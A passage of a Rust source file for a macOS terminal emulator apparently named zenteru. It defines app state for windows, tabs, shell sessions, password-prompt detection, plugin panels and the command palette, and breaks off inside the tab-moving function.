//! Application state and behaviour, independent of AppKit plumbing (which
//! lives in `view.rs`). Everything here runs on the main thread.

use std::collections::HashMap;
use std::path::PathBuf;
use std::process::Child;
use std::sync::Arc;
use std::sync::atomic::{AtomicU64, Ordering};
use std::time::{Duration, Instant};

use zenteru_term::api::{ApiServer, ConnId, Incoming};
use zenteru_term::input::{self, EditAction, Key, Mods, MouseAction, MouseButton};
use zenteru_term::json::Json;
use zenteru_term::session::{Session, SessionConfig};
use zenteru_term::term::{Event, MouseMode, PromptPhase};
use zenteru_text::secret::{SecretMemory, prompt_asks_for_secret};

use crate::glass::Shade;
use crate::keystroke::Press;
use crate::platform;
use crate::render::Renderer;
use crate::settings::Glass;
use crate::view::WinHandle;

pub const TAB_BAR_PT: f64 = 38.0;
/// The status bar under the terminal: shell, folder, date and time.
pub const STATUS_BAR_PT: f64 = 28.0;
pub const PAD_PT: f64 = 6.0;
pub const PANEL_PT: f64 = 400.0;
pub const PANEL_MIN_PT: f64 = 240.0;
pub const TRAFFIC_LIGHTS_PT: f64 = 78.0;
/// The stretch of the tab bar between the last tab and the header buttons
/// that never holds a tab, however many there are: the window is dragged
/// by it.
pub const BAR_GRIP_PT: f64 = 64.0;
/// How long a tab that isn't showing wears 🔔 after its bell rang.
pub const BELL_SHOWN: Duration = Duration::from_millis(1200);
/// After something happened, `tick` runs a few more times, this long
/// after it. The tty's modes change without an event to say so: a
/// password prompt turns echo off, and on again once it has its line.
const SETTLE: [Duration; 4] = [Duration::from_millis(16), Duration::from_millis(66), Duration::from_millis(250), Duration::from_secs(1)];

/// Title providers hear of a program once it has been in the foreground this
/// long: the shell runs little helpers around every command line.
const JOB_SETTLED: Duration = Duration::from_millis(50);

/// A program that brackets a repaint (synchronized output, mode 2026) is
/// not drawn in the middle of it, unless the repaint takes longer than
/// this: then it is drawn as it stands, so that a program that never
/// ends one can't freeze the window.
const SYNC_MAX: Duration = Duration::from_millis(150);

/// The least time between two looks at what the sessions printed, and
/// between two ticks by the clock (the timer this replaced ran at 120 Hz).
const TICK_MIN: Duration = Duration::from_micros(8333);

/// How often output that nobody can see is looked at.
const UNSEEN_POLL: Duration = Duration::from_millis(33);
/// How long a new shell may take to its first prompt before the line its tab
/// was opened for is sent anyway.
const FIRST_PROMPT_MAX: Duration = Duration::from_secs(2);

/// What the main loop (view.rs) is to do about `App::tick`.
pub enum Due {
    /// There is work for it, no earlier than this (ticks and frames are
    /// paced).
    Work(Instant),
    /// Nothing until the clock says this.
    Later(Instant),
}

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum Focus {
    Terminal,
    Panel,
}

#[derive(Clone, Debug, Default)]
pub struct Layout {
    pub scale: f64,
    pub w: f32,
    pub h: f32,
    pub tabbar_h: f32,
    pub status_h: f32,
    pub term_x: f32,
    pub term_y: f32,
    pub cols: usize,
    pub rows: usize,
    pub cell_w: f32,
    pub cell_h: f32,
    pub panel_x: f32,
    pub panel_w: f32,
}

/// What a tab shows: a terminal session, or the settings page
/// (settings_page.rs). At most one settings tab exists per app.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum TabKind {
    Term(String),
    Settings,
}

pub struct Tab {
    pub id: String,
    pub kind: TabKind,
    pub title: Option<String>,
}

impl Tab {
    /// The tab's session, if it is a terminal tab.
    pub fn session(&self) -> Option<&str> {
        match &self.kind {
            TabKind::Term(s) => Some(s),
            TabKind::Settings => None,
        }
    }

    pub fn is_settings(&self) -> bool {
        self.kind == TabKind::Settings
    }
}

#[derive(Clone, Debug)]
pub struct TabDrag {
    pub tab_id: String,
    pub grab_dx: f32,
    pub start_x: f32,
    pub mouse_x: f32,
    pub moved: bool,
    pub detached: bool,
    /// Screen position (points) of the last drag event, for window moves.
    pub last_screen: (f64, f64),
}

#[derive(Clone, Debug, Default)]
pub struct Hits {
    /// (tab id, x, w) in pixels.
    pub tabs: Vec<(String, f32, f32)>,
    /// (tab id, the title drawn for it).
    pub titles: Vec<(String, String)>,
    pub close: Vec<(String, f32, f32, f32, f32)>,
    pub new_tab: (f32, f32, f32, f32),
    /// Header buttons: `commands` and `settings`.
    pub commands: [f32; 4],
    /// The command palette while it is open: its panel, and its rows
    /// (index into the matching commands, rect).
    pub palette: [f32; 4],
    pub palette_rows: Vec<(usize, [f32; 4])>,
    pub settings: [f32; 4],
    /// Panel buttons: (panel id, message id, action id, rect).
    pub actions: Vec<(String, u64, String, [f32; 4])>,
    pub modes: Vec<(String, String, [f32; 4])>,
    pub panel_input: [f32; 4],
    pub panel_close: [f32; 4],
    /// The panel's draggable left edge.
    pub panel_edge: [f32; 4],
    /// Laid-out input lines (first char, text), the first one shown, and the
    /// text origin — to map clicks to char indices.
    pub panel_lines: Vec<(usize, String)>,
    pub panel_first_line: usize,
    pub panel_text_origin: (f32, f32),
    /// Scratchpad panels: one per pad (see `Pad`).
    pub pads: Vec<PadHit>,
    /// Scratchpad buttons: (panel id, pad index, append all?, rect).
    pub pad_buttons: Vec<(String, usize, bool, [f32; 4])>,
    /// Where the IME candidate window should appear (pixels).
    pub ime: [f32; 4],
    /// The settings page (settings_page.rs).
    pub page: crate::settings_page::PageHits,
    /// Buttons of the question that is up (close_guard.rs).
    pub confirm: Vec<(Confirm, [f32; 4])>,
    /// Notice buttons: (notice id, its action? else ×, rect).
    pub notices: Vec<(u64, bool, [f32; 4])>,
    /// The password banner's buttons: (send anyway?, rect).
    pub secret: Vec<(bool, [f32; 4])>,
    /// The offer beside sudo's password field to set Touch ID up for it.
    pub touch_id: [f32; 4],
    /// Tooltips: (rect in pixels, text). Shown natively (view.rs).
    pub tips: Vec<([f32; 4], String)>,
}

/// A button of the question that is up.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Confirm {
    /// Go ahead with this one.
    Go(crate::close_guard::Question),
    /// Leave things as they are: the rest of the question's bar too.
    Keep,
}

/// Where a scratchpad pad was drawn: its box, laid-out lines, the first
/// line shown, the text origin, and how many lines fit.
#[derive(Clone, Debug, Default)]
pub struct PadHit {
    pub rect: [f32; 4],
    pub lines: Vec<(usize, String)>,
    pub first: usize,
    pub origin: (f32, f32),
    pub rows: usize,
}

/// The command palette (see commands.rs): ⌘⇧P or the `commands` button.
#[derive(Default)]
pub struct Palette {
    pub text: String,
    /// The highlighted row: Enter runs it.
    pub selected: usize,
    pub message: Option<String>,
    pub preedit: String,
}

pub struct Win {
    pub id: String,
    pub handle: WinHandle,
    pub tabs: Vec<Tab>,
    pub active: usize,
    pub panel: Option<String>,
    pub focus: Focus,
    pub palette: Option<Palette>,
    pub drag: Option<TabDrag>,
    pub hover_tab: Option<String>,
    pub layout: Layout,
    pub hits: Hits,
    pub dirty: bool,
    /// When the oldest output of the active tab that no frame has shown
    /// yet arrived (`render::media_ns`; 0: all of it is on screen).
    pub unseen: u64,
    /// Its display has no use for another frame before this (`ui::draw`
    /// sets it, a frame's time ahead).
    pub next_frame: Instant,
    /// When its last frame was begun, and whether one more may come before
    /// `next_frame`: the first frame after a rest earns that (`frame_at`).
    pub drawn: Instant,
    pub spare: bool,
    /// A selection drag in the panel input is in progress.
    pub panel_drag: bool,
    /// Dragging the panel's edge: (pointer x at press in px, width pt at press).
    pub panel_resize: Option<(f32, f64)>,
    /// The pointer is over the panel's edge (resize cursor shown).
    pub edge_hover: bool,
    /// How opaque its sumi is, by what is behind it.
    pub shade: Shade,
}

impl Win {
    pub fn active_session(&self) -> Option<&str> {
        self.tabs.get(self.active).and_then(|t| t.session())
    }

    /// The active tab is the settings page.
    pub fn on_settings(&self) -> bool {
        self.tabs.get(self.active).is_some_and(|t| t.is_settings())
    }

    pub fn active_tab_id(&self) -> Option<String> {
        self.tabs.get(self.active).map(|t| t.id.clone())
    }

    /// When it may be drawn next. Frames keep the display's frame time
    /// apart, but the first one after a rest may be followed by a second
    /// at once: it is often not the one that matters (a key marks the
    /// window before the program has answered; a repaint arrives in two
    /// pieces), and the display has room for both.
    pub fn frame_at(&self, now: Instant) -> Instant {
        if self.spare { now.min(self.next_frame) } else { self.next_frame }
    }
}

#[derive(Clone, Copy, Debug, PartialEq)]
pub struct Pos {
    pub line: u64,
    pub col: usize,
}

#[derive(Clone, Debug)]
pub struct Selection {
    pub anchor: Pos,
    pub head: Pos,
}

impl Selection {
    pub fn ordered(&self) -> (Pos, Pos) {
        if (self.anchor.line, self.anchor.col) <= (self.head.line, self.head.col) {
            (self.anchor, self.head)
        } else {
            (self.head, self.anchor)
        }
    }
}

#[derive(Clone, Debug)]
pub struct MenuItem {
    pub text: String,
    pub delete_before: usize,
    pub display: String,
    pub annotation: String,
    pub source: String,
}

pub struct CompletionMenu {
    pub items: Vec<MenuItem>,
    pub selected: usize,
}

pub struct Sess {
    pub s: Session,
    /// When the oldest output `poll_sessions` hasn't looked at yet
    /// arrived, stamped by the reader thread (0: none).
    pub fresh: Arc<AtomicU64>,
    /// Since when a tick has seen it in the middle of a synchronized
    /// update (`mid_update`).
    pub sync_since: Option<Instant>,
    pub window_id: String,
    pub tab_id: String,
    pub title: String,
    /// The title a plugin's title provider gave it.
    pub provided: Option<String>,
    /// What the title providers were last asked about.
    title_asked: Option<TitleFacts>,
    /// Another program than they were asked about has the foreground, since
    /// when (`JOB_SETTLED`).
    new_job: Option<(Option<String>, Instant)>,
    pub pwd: crate::password::Field,
    /// The prompt asks for a secret but the tty echoes: warn. Where the
    /// cursor was (line, column) before anything was typed.
    pub echoed: Option<(u64, usize)>,
    /// A raw-mode secret prompt (gh, inquirer, npm…): echo off without
    /// canonical mode, detected from the prompt text; sticky until Enter.
    pub raw_pw: bool,
    /// Absolute line of the raw secret prompt; leaving it ends the field.
    pub raw_pw_line: u64,
    /// Absolute line the cursor was on when the user last typed. A line
    /// the user typed on is their text, not a program's prompt, so it
    /// never starts a raw secret field.
    pub typed_line: Option<u64>,
    /// The command line contains a remembered password.
    pub secret_in_line: bool,
    pub confirm_enter: bool,
    pub selection: Option<Selection>,
    pub preedit: String,
    pub menu: Option<CompletionMenu>,
    pub comp_pending: Option<(String, Instant)>,
    /// Typed while a completion is awaited, and the keys that typed it.
    pub queued: Vec<(Vec<u8>, Option<Press>)>,
    /// Something was typed on the current line (since Enter / ⌃C / ⌃U).
    pub line_typed: bool,
    /// Rough length of what's been typed on the line (backspace counts down).
    pub line_len: usize,
    pub vars: HashMap<String, String>,
    pub scroll_accum: f64,
    pub bell: Option<Instant>,
    pub last_phase: PromptPhase,
    /// The unit pressed on (start, end, unit) while a selection drag is live.
    pub sel_origin: Option<(Pos, Pos, u8)>,
    /// A ⌘/⌃-click opened something: its drag and release are spent too.
    pub open_click: bool,
    /// The line a new tab was opened for, until its shell takes it or, at
    /// the latest, this time (`enter_first`).
    pub first_line: Option<(String, Instant)>,
    /// Paces the notifications its output asks for (OSC 9 / 777).
    pub notify_gate: platform::NotifyGate,
}

/// What a title provider goes by.
#[derive(Clone, PartialEq, Eq)]
struct TitleFacts {
    /// The title without a provider.
    title: String,
    cwd: Option<String>,
    /// The program in the foreground.
    command: Option<String>,
}

impl Sess {
    /// Its title without a provider: the program's, or the job running in it.
    pub fn own_title(&self) -> String {
        if !self.title.is_empty() {
            return self.title.clone();
        }
        self.s.job_name().filter(|j| !j.is_empty()).unwrap_or_else(|| "zenteru".into())
    }

    /// Something other than an idle shell runs in it.
    pub fn busy(&self) -> bool {
        !self.s.is_shell_foreground()
    }

    /// These bytes are about to go to the pty. A line break in them, while
    /// the shell itself waits at its prompt (the kernel says who has the
    /// tty), is a command being entered: the terminal reports the next
    /// command start as one to remember. Prompt marks alone can't be
    /// trusted with that: they are output, and any program, file or remote
    /// host can print them around a command line of its choosing.
    pub fn sending(&self, bytes: &[u8]) {
        if bytes.iter().any(|&b| b == b'\r' || b == b'\n') && self.s.is_shell_foreground() {
            self.s.term.lock().unwrap().line_entered();
        }
    }

    /// The foreground program's short name: `cargo`, `claude`.
    pub fn job_label(&self) -> String {
        let job = self.s.job_name().unwrap_or_default();
        job.rsplit('/').next().unwrap_or("").trim_start_matches('-').to_string()
    }
}

#[derive(Clone)]
pub struct PanelMsg {
    pub id: u64,
    pub role: String,
    pub text: String,
    pub actions: Vec<(String, String)>,
    /// Rich content (images, styled text, code, progress…), after `text`.
    pub blocks: Vec<crate::blocks::Block>,
}

pub struct Panel {
    pub id: String,
    pub conn: ConnId,
    pub title: String,
    pub window_id: String,
    pub messages: Vec<PanelMsg>,
    pub status: String,
    pub modes: Vec<String>,
    pub mode: String,
    pub input: String,
    pub cursor: usize,
    pub preedit: String,
    pub scroll: usize,
    pub visible: bool,
    /// Mask the input as ● (setenvvar values, tokens).
    pub input_secret: bool,
    /// Selection anchor in the input (char index); see textfield.rs.
    pub anchor: Option<usize>,
    /// Scratchpad panels (`panel.create {kind: "scratchpad"}`): stacked
    /// multi-line text areas instead of a transcript. Empty for chat panels.
    /// The focused pad's text, caret and anchor live in `input` / `cursor` /
    /// `anchor` (so textfield.rs edits it); the others are stored here.
    pub pads: Vec<Pad>,
    /// The focused pad.
    pub pad: usize,
    next_msg: u64,
}

pub struct Pad {
    pub label: String,
    /// Shown as ●, never copied, never sent to plugins.
    pub secret: bool,
    pub text: String,
    pub cursor: usize,
    pub anchor: Option<usize>,
    /// First line shown (render keeps it in range).
    pub top: std::cell::Cell<usize>,
    /// Scroll to the caret on the next draw (false after the wheel).
    pub follow: std::cell::Cell<bool>,
}

impl Pad {
    pub fn new(label: &str, secret: bool) -> Pad {
        Pad { label: label.to_string(), secret, text: String::new(), cursor: 0, anchor: None, top: 0.into(), follow: true.into() }
    }
}

enum PendingCall {
    Completion { session: String },
    Drop { session: String, items: Json, source: String, rest: Vec<String> },
    Command,
    /// A title provider's title for a session, and who to ask next.
    Title { session: String, rest: Vec<String> },
    /// `rpc.call` from another plugin: relay the answer.
    Relay { conn: ConnId, id: Json },
}

struct ShellWaiter {
    conn: ConnId,
    req: Json,
    session: String,
    deadline: Instant,
}

struct CallWait {
    kind: PendingCall,
    deadline: Instant,
}

pub struct App {
    /// The key press being handled, if one is (`keystroke` events).
    pub pressed: Option<Press>,
    /// The title providers there were at the last look (`ask_titles`);
    /// none when that no longer counts.
    title_providers: Option<Vec<(ConnId, String)>>,
    /// Requests to close a tab that wait for the user's answer in it: who
    /// asked, the request's id, the tab.
    closing: Vec<(ConnId, Json, String)>,
    pub renderer: Renderer,
    /// Minutes since the epoch at the last status-bar clock draw.
    last_minute: i64,
    pub windows: Vec<Win>,
    pub sessions: HashMap<String, Sess>,
    pub panels: HashMap<String, Panel>,
    pub api: Option<ApiServer>,
    next_id: u64,
    pub secrets: SecretMemory,
    calls: HashMap<String, CallWait>,
    shell_waiters: Vec<ShellWaiter>,
    pub run_dir: PathBuf,
    pub transient_dir: PathBuf,
    plugins: Vec<(String, Child)>,
    /// The search for a Python to run the plugins with. It has to start
    /// one to ask its version, so `new` begins it on a thread of its own,
    /// alongside the rest of the launch; `start_plugins` collects it.
    python: Option<std::thread::JoinHandle<Option<PathBuf>>>,
    pub cookie: String,
    pub resources: PathBuf,
    pub key_window: Option<String>,
    pending_alerts: Vec<(ConnId, Json, String, String, Vec<String>)>,
    /// Left ⌘ + right ⌘ opens the command palette (`command-chord`).
    pub cmd_chord: crate::chord::Chord,
    pub cmd_chord_on: bool,
    /// ⌥ + ⌘ does too, under the same switch: for keyboards with one ⌘.
    pub alt_chord: crate::chord::Chord,
    /// Left ⌥ + right ⌥ opens the agentic helper (`option-to-agent`), or
    /// the command palette when there is none.
    pub opt_chord: crate::chord::Chord,
    /// What left ⌥ + right ⌥ opens (settings).
    pub opt_chord_to: crate::settings::OptChord,
    /// Asks before closing, quitting or running a script (close_guard.rs).
    pub close_guard: crate::close_guard::Guard,
    /// What right ⌘W does (settings).
    pub right_w: crate::close_guard::RightW,
    /// Notices next to their cause (src/notices.rs).
    pub notices: crate::notices::Board,
    /// The settings tab's state (src/settings_page.rs).
    pub settings_ui: crate::settings_page::SettingsUi,
    /// Launch splash (settings).
    pub splash_on: bool,
    /// Quit at the next chance outside the app borrow (the view does it).
    pub quit_requested: bool,
    /// `option-to-agent set-helper NAME`: the helper it prefers.
    pub default_agent: Option<String>,
    /// The helper last opened or handed a line from the palette.
    pub recent_agent: Option<String>,
    /// Every theme there is, and the chosen one by id (settings: `theme`).
    pub themes: std::rc::Rc<crate::themes::Themes>,
    pub theme: String,
    /// Why that one isn't in use, as a notice says it.
    pub theme_missed: Option<String>,
    /// Theme files are to be chosen: the view shows the panel for it once
    /// the app is no longer borrowed.
    pub import_asked: bool,
    /// How see-through the windows are (settings: `window`).
    pub glass: Glass,
    /// A tab was right-clicked: the view pops its menu up once the app is
    /// no longer borrowed (the menu runs its own event loop).
    pub tab_menu: Option<String>,
    /// Show the ゼ splash in the first session at launch.
    splash_pending: bool,
    /// Side-panel width in points (dragging its edge changes it; saved).
    pub panel_width_pt: f64,
    /// Results of background jobs (music, open): said, or a notice.
    jobs_tx: std::sync::mpsc::Sender<JobDone>,
    jobs_rx: std::sync::mpsc::Receiver<JobDone>,
    last_screen_emit: Instant,
    screen_emit_due: Vec<String>,
    /// When `tick` last ran, and when one last found that a session had
    /// printed: what they pace is in `due`.
    ticked: Instant,
    heard: Instant,
    /// When the status bar's clock next shows another minute.
    minute_at: Instant,
    /// Something happened since the last tick (output, typing, a request):
    /// the `SETTLE` ticks start over.
    stirred: bool,
    /// Since when things are settling, and the `SETTLE` tick that is next.
    settle: (Instant, usize),
    /// The keyboard is in a password field (`sync_input_source`).
    latin: Option<LatinOnly>,
}

/// Only Latin letters can be typed in the window: the input source that was
/// selected before, if AppKit had to select another, and that one's id.
struct LatinOnly {
    wid: String,
    before: Option<(platform::InputSource, String)>,
}

/// A background job finished: where it was started, what came of it, and
/// what retrying it would run.
pub struct JobDone {
    pub window: String,
    pub tab: Option<String>,
    pub result: Result<String, String>,
    pub retry: Option<crate::notices::NoticeAction>,
}

fn rand_u64() -> u64 {
    zenteru_term::api::random_cookie().ok().and_then(|c| u64::from_str_radix(&c[..16], 16).ok()).unwrap_or(0x9e37_79b9_7f4a_7c15)
}

impl App {
    pub fn new() -> App {
        let python = std::thread::Builder::new().name("find-python".into()).spawn(platform::find_python).ok();
        let resources = platform::resources_dir();
        let rt = platform::runtime_dir();
        let run_dir = match &rt {
            Some(rt) => {
                clean_stale_runs(rt);
                rt.join(format!("run-{}", std::process::id()))
            }
            // No directory of our own: nothing is written anywhere else
            // (shells can't start; the notice says so).
            None => PathBuf::from("/dev/null/zenteru"),
        };
        let transient_dir = run_dir.join("transient");
        let _ = std::fs::create_dir_all(&transient_dir);
        set_private(&run_dir);
        set_private(&transient_dir);
        let jobs = std::sync::mpsc::channel();
        // Without randomness for the cookie there is no API at all.
        let api = rt.as_deref().map(|rt| zenteru_term::api::random_cookie().and_then(|c| Ok((ApiServer::start(rt, c.clone(), zenteru_text::brand::VERSION)?, c))));
        let (api, cookie) = match api {
            Some(Ok((a, c))) => {
                // Requests are answered as they arrive (`service`).
                a.on_incoming(Arc::new(crate::view::wake_service));
                (Some(a), c)
            }
            Some(Err(e)) => {
                eprintln!("zenteru: plugin API unavailable: {e}");
                (None, String::new())
            }
            None => (None, String::new()),
        };
        let saved = crate::settings::load();
        // Settings win over the environment; the environment over defaults.
        let font_size = saved
            .get("font_size")
            .as_f64()
            .or_else(|| std::env::var("ZENTERU_FONT_SIZE").ok().and_then(|s| s.parse().ok()))
            .unwrap_or(crate::settings::FONT_DEFAULT)
            .clamp(crate::settings::FONT_MIN, crate::settings::FONT_MAX);
        if let Some(v) = saved.get("sino_display").as_str() {
            zenteru_text::sino::SinoDisplay::set(zenteru_text::sino::SinoDisplay::parse(v));
        }
        let mut renderer = Renderer::new(font_size);
        renderer.latin_font = saved.get("font").as_str().map(str::trim).filter(|s| !s.is_empty()).map(String::from);
        let splash_on = saved.get("splash").as_bool().unwrap_or(true);
        let themes = crate::themes::Themes::read(&crate::themes::dir());
        let theme = saved.get("theme").as_str().unwrap_or(&themes.all[0].id).to_string();
        zenteru_text::palette::set(themes.chosen(&theme).colors);
        App {
            last_minute: 0,
            renderer,
            windows: Vec::new(),
            sessions: HashMap::new(),
            panels: HashMap::new(),
            api,
            next_id: 1,
            secrets: SecretMemory::new(rand_u64()),
            calls: HashMap::new(),
            shell_waiters: Vec::new(),
            run_dir,
            transient_dir,
            plugins: Vec::new(),
            python,
            cookie,
            resources,
            key_window: None,
            pending_alerts: Vec::new(),
            cmd_chord: crate::chord::Chord::command(),
            opt_chord: crate::chord::Chord::option(),
            alt_chord: crate::chord::Chord::option_command(),
            close_guard: Default::default(),
            right_w: crate::close_guard::RightW::parse(saved.get("right_cmd_w").as_str().unwrap_or("ask")),
            notices: Default::default(),
            settings_ui: Default::default(),
            splash_on,
            quit_requested: false,
            opt_chord_to: crate::settings::OptChord::from_settings(&saved),
            default_agent: saved.get("default_agent").as_str().map(String::from),
            recent_agent: saved.get("recent_agent").as_str().map(String::from),
            cmd_chord_on: crate::settings::cmd_chord(&saved),
            themes: std::rc::Rc::new(themes),
            theme,
            theme_missed: None,
            import_asked: false,
            glass: Glass::from_settings(&saved),
            tab_menu: None,
            jobs_tx: jobs.0,
            jobs_rx: jobs.1,
            panel_width_pt: saved.get("panel_width").as_f64().unwrap_or(PANEL_PT).max(PANEL_MIN_PT),
            splash_pending: std::env::var("ZENTERU_SPLASH").map_or(splash_on, |v| v != "0"),
            last_screen_emit: Instant::now(),
            screen_emit_due: Vec::new(),
            ticked: Instant::now(),
            heard: Instant::now(),
            minute_at: Instant::now(),
            stirred: true,
            settle: (Instant::now(), 0),
            latin: None,
            pressed: None,
            title_providers: Some(Vec::new()),
            closing: Vec::new(),
        }
    }

    pub fn new_id(&mut self, prefix: char) -> String {
        self.id(prefix)
    }

    pub fn emit_layout(&self) {
        self.emit("layout", None, Json::obj());
    }

    pub fn mark_dirty(&mut self, sid: &str) {
        self.mark_session_dirty(sid);
    }

    fn id(&mut self, prefix: char) -> String {
        let n = self.next_id;
        self.next_id += 1;
        format!("{prefix}{n}")
    }

    pub fn win_index(&self, id: &str) -> Option<usize> {
        self.windows.iter().position(|w| w.id == id)
    }

    pub fn win(&mut self, id: &str) -> Option<&mut Win> {
        self.windows.iter_mut().find(|w| w.id == id)
    }

    fn emit(&self, kind: &str, session: Option<&str>, data: Json) {
        if let Some(api) = &self.api {
            api.emit(kind, session, data);
        }
    }

    // ---- windows / tabs / sessions ------------------------------------

    /// Create a window with one new tab. `frame_origin` is a screen point
    /// (for tabs dragged out of another window).
    pub fn new_window(&mut self, command: Option<&str>, cwd: Option<&str>, frame_origin: Option<(f64, f64)>) -> (String, String, String) {
        let wid = self.id('w');
        let handle = crate::view::create_window(&wid, frame_origin, self.renderer.device(), self.windows.len(), self.glass);
        let shade = self.new_shade();
        let win = Win {
            id: wid.clone(),
            handle,
            tabs: Vec::new(),
            active: 0,
            panel: None,
            focus: Focus::Terminal,
            palette: None,
            drag: None,
            hover_tab: None,
            layout: Layout::default(),
            hits: Hits::default(),
            dirty: true,
            unseen: 0,
            next_frame: Instant::now(),
            drawn: Instant::now(),
            spare: false,
            panel_drag: false,
            panel_resize: None,
            edge_hover: false,
            shade,
        };
        self.windows.push(win);
        self.relayout(&wid);
        let (tid, sid) = self.new_tab(&wid, command, cwd, None).unwrap_or_default();
        if let Some(w) = self.win(&wid) {
            w.handle.show();
        }
        self.emit("layout", None, Json::obj());
        (wid, tid, sid)
    }

    pub fn new_tab(&mut self, wid: &str, command: Option<&str>, cwd: Option<&str>, index: Option<usize>) -> Option<(String, String)> {
        let wi = self.win_index(wid)?;
        // Inherit the working directory of the current tab.
        let inherit = self.windows[wi].active_session().and_then(|s| self.sessions.get(s)).and_then(|s| s.s.cwd());
        let cwd = cwd.map(String::from).or(inherit);
        let l = self.windows[wi].layout.clone();
        let (cols, rows) = (l.cols.max(10), l.rows.max(3));
        let sid = self.id('s');
        let tid = self.id('t');
        let fonts = self.renderer.fonts(l.scale.max(1.0));
        let cell_px = (fonts.cell_w as u16, fonts.cell_h as u16);
        let si = self.resources.join("shell");
        let sock = self.api.as_ref().map(|a| a.socket_path.clone());
        let session = Session::spawn(SessionConfig {
            id: sid.clone(),
            cols: cols as u16,
            rows: rows as u16,
            cell_px,
            cwd: cwd.as_deref().map(std::path::Path::new),
            command,
            shell_integration: si.is_dir().then_some(si.as_path()),
            dir: self.run_dir.join("sessions").join(&sid),
            api_socket: sock.as_deref(),
            extra_env: vec![],
        });
        let session = match session {
            Ok(s) => s,
            Err(e) => {
                platform::notify("zenteru", &format!("could not start a shell: {e}"));
                return None;
            }
        };
        // The reader thread says when output arrives.
        let fresh = Arc::new(AtomicU64::new(0));
        session.on_output({
            let fresh = fresh.clone();
            Arc::new(move || {
                let _ = fresh.compare_exchange(0, crate::render::media_ns(), Ordering::AcqRel, Ordering::Relaxed);
                crate::view::wake();
            })
        });
        self.sessions.insert(
            sid.clone(),
            Sess {
                s: session,
                fresh,
                sync_since: None,
                window_id: wid.to_string(),
                tab_id: tid.clone(),
                title: String::new(),
                provided: None,
                title_asked: None,
                new_job: None,
                pwd: Default::default(),
                echoed: None,
                raw_pw: false,
                raw_pw_line: 0,
                typed_line: None,
                secret_in_line: false,
                confirm_enter: false,
                selection: None,
                preedit: String::new(),
                menu: None,
                comp_pending: None,
                queued: Vec::new(),
                line_typed: false,
                line_len: 0,
                vars: HashMap::new(),
                scroll_accum: 0.0,
                bell: None,
                last_phase: PromptPhase::Unknown,
                sel_origin: None,
                open_click: false,
                first_line: None,
                notify_gate: platform::NotifyGate::new(Instant::now()),
            },
        );
        if std::mem::take(&mut self.splash_pending) {
            // Launch splash: printed before the shell's first prompt.
            let art = crate::splash::render(&self.splash_info(Some(&sid)));
            self.with_term(&sid, |t| t.feed(art.as_bytes()));
        }
        let w = &mut self.windows[wi];
        let at = index.unwrap_or(if w.tabs.is_empty() { 0 } else { w.active + 1 }).min(w.tabs.len());
        w.tabs.insert(at, Tab { id: tid.clone(), kind: TabKind::Term(sid.clone()), title: None });
        w.active = at;
        w.dirty = true;
        self.emit("new_session", Some(&sid), Json::obj().with("session_id", sid.as_str()).with("tab_id", tid.as_str()).with("window_id", wid));
        self.emit("layout", None, Json::obj());
        Some((tid, sid))
    }

    /// Open files and folders handed to the app (Finder, `open`, the
    /// `zenteru FILE` command): a folder gets a shell there; a script runs
    /// in a new shell tab in its folder, as if typed, and the shell stays
    /// for its output. Tabs go to `wid` (the key window) or a new window.
    pub fn open_paths(&mut self, wid: Option<&str>, paths: &[PathBuf]) {
        let mut wid = wid.filter(|w| self.win_index(w).is_some()).map(String::from);
        for path in paths {
            let Some(OpenPlan { cwd, line }) = open_plan(path) else {
                platform::notify("zenteru", &format!("can't open {}", path.display()));
                continue;
            };
            let cwd = cwd.to_string_lossy().into_owned();
            let sid = match &wid {
                Some(w) => self.new_tab(w, None, Some(&cwd), None).map(|(_, sid)| sid),
                None => {
                    let (w, _, sid) = self.new_window(None, Some(&cwd), None);
                    wid = Some(w);
                    Some(sid)
                }
            };
            if let (Some(sid), Some(line)) = (sid, line) {
                self.enter_first(&sid, line);
            }
        }
        if let Some(w) = wid.as_deref().and_then(|w| self.win(w)) {
            w.handle.show();
        }
    }

    pub fn find_tab(&self, tid: &str) -> Option<(usize, usize)> {
        self.windows.iter().enumerate().find_map(|(wi, w)| w.tabs.iter().position(|t| t.id == tid).map(|ti| (wi, ti)))
    }

    pub fn close_tab(&mut self, tid: &str) {
        let Some((wi, ti)) = self.find_tab(tid) else { return };
        let tab = self.windows[wi].tabs.remove(ti);
        self.close_guard.forget_tab(tid);
        self.notices.forget_tab(tid);
        if tab.is_settings() {
            self.settings_ui = Default::default();
        }
        if let Some(s) = tab.session().and_then(|sid| self.sessions.remove(sid)) {
            s.s.hangup();
            let sid = tab.session().unwrap_or_default();
            self.emit("terminate_session", Some(sid), Json::obj().with("session_id", sid));
        }
        let w = &mut self.windows[wi];
        if w.tabs.is_empty() {
            let w = self.windows.remove(wi);
            self.notices.forget_window(&w.id);
            self.close_guard.forget_window(&w.id);
            w.handle.close();
        } else {
            if w.active >= ti && w.active > 0 {
                w.active -= 1;
            }
            w.dirty = true;
        }
        self.emit("layout", None, Json::obj());
    }

    /// The window's red button: closes it at once while only idle shells are
    /// in it, else a bar under its tabs asks.
    pub fn close_window_or_ask(&mut self, wid: &str) {
        let Some(wi) = self.win_index(wid) else { return };
        if self.windows[wi].tabs.iter().any(|t| self.tab_busy(&t.id)) {
            self.ask(crate::close_guard::Question::Window(wid.to_string()));
        } else {
            self.close_window(wid);
        }
    }

    pub fn close_window(&mut self, wid: &str) {
        let Some(wi) = self.win_index(wid) else { return };
        let ids: Vec<String> = self.windows[wi].tabs.iter().map(|t| t.id.clone()).collect();
        for t in ids {
            self.close_tab(&t);
        }
    }

    pub fn activate_tab(&mut self, tid: &str) {
        let Some((wi, ti)) = self.find_tab(tid) else { return };
        let w = &mut self.windows[wi];
        w.active = ti;
        w.dirty = true;
        w.handle.focus();
        let sid = w.tabs[ti].session().map(String::from);
        self.emit("focus", sid.as_deref(), Json::obj().with("tab_id", tid).with("session_id", sid.clone()).with("active", true));
    }

    /// Move a tab to `to_win` at `index` ("new" window when `to_win` is None).
    pub fn move_tab(&mut self, tid: &str, to_win: Option<&str>, index: usize, origin: Option<(f64, f64)>) {
        let Some((wi, ti)) = self.find_tab(tid) else { return };
        let from_id = self.windows[wi].id.clone();
        let target = match to_win {
            Some(t) if t == from_id => {
                let w = &mut self.windows[wi];
                let tab = w.tabs.remove(ti);
                let idx = index.min(w.tabs.len());
                w.tabs.insert(idx, tab);
                w.active = idx;
                w.dirty = true;
                self.emit("layout", None, Json::obj());
                return;
            }
            // (Checked before the tab is taken out of its window below.)
